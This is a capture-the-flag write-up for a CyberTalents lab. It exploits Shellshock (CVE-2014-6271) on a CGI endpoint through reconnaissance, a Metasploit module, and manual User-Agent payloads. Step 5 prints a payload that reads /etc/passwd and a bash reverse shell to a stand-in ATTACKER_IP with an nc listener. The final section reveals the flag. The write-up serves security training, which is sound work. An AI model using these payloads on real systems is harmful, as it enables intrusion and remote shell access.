# INSIDE

| Field | Details |
| :--- | :--- |
| **Platform** | CyberTalents |
| **Category** |  |
| **Difficulty** | Medium |

---

## Overview

A target system exposes standard network services and a web interface vulnerable to Shellshock (`CVE-2014-6271`), leading to access on the box and a file inside `/home`.

---

## Reconnaissance & Approach

Started with fast port discovery to map open TCP ports, followed by service/script fingerprinting on those ports. Since that initial pass didn't point straight to the flag, I checked the page source for clues and ran Nikto against the web server, which surfaced Shellshock (`CVE-2014-6271`).

---

## Exploitation / Solution Steps

1. **Port and service enumeration:** Ran a fast scan first to see open ports (`22`, `80`, and `3389`), then ran a deeper scan with version detection, default scripts, and OS/detection flags scoped to those ports:

   ```bash
   nmap <TARGET_IP> -T5
   nmap <TARGET_IP> -T5 -sV -sC -A -p 22,80,3389
   ```

2. **Source inspection and web scan:** Checked the HTML source and spotted a comment pointing to `/home`. Ran Nikto against `<TARGET_IP>`, which flagged `CVE-2014-6271` (Shellshock):

   ```bash
   nikto --host <TARGET_IP>
   ```

3. **Metasploit exploitation:** Searched Metasploit for `cve-2014-6271`, selected result `1`, checked options, set `RHOSTS` and `TARGETURI` to `/cgi-bin/status`, and ran it to get a Meterpreter session:

   ```text
   search cve-2014-6271
   use 1
   options
   set RHOSTS <TARGET_IP>
   set TARGETURI /cgi-bin/status
   run
   ```

4. **Read the file under `/home`:** Listed `/home` and read the `inside` file from the session:

   ```bash
   ls -la /home
   cat /home/inside
   ```

5. **Alternative manual Shellshock approach (`User-Agent`):** Tested Shellshock manually via the `User-Agent` header—starting with a file-read check (`/etc/passwd`) and also using a listener on port `4444` with a `User-Agent` shell payload pointing back to `ATTACKER_IP`:

   ```bash
   nc -lvnp 4444
   ```

   ```http
   User-Agent: () { :; }; echo; /bin/cat /etc/passwd
   ```

   ```http
   User-Agent: () { :; }; echo; /bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
   ```

   Once shell access is obtained, `/home/inside` can be read the same way.

   ```markdown
   <!-- [TODO: Optional screenshot] ![Step Screenshot](./images/step1.png) -->
   ```

---

## Remediation / Key Takeaway

Patch vulnerable Bash/CGI components (`CVE-2014-6271` / Shellshock) promptly, avoid exposing outdated or unnecessary CGI endpoints, and keep sensitive files or hints out of HTML comments and improperly scoped directories.

---

## Flag

<details>
<summary>🚩 Reveal Flag</summary>

```text
FLAG{InSiDe_ShOcK_WaVe_StAy_HoMe_StAy_SaFe}
```

</details>
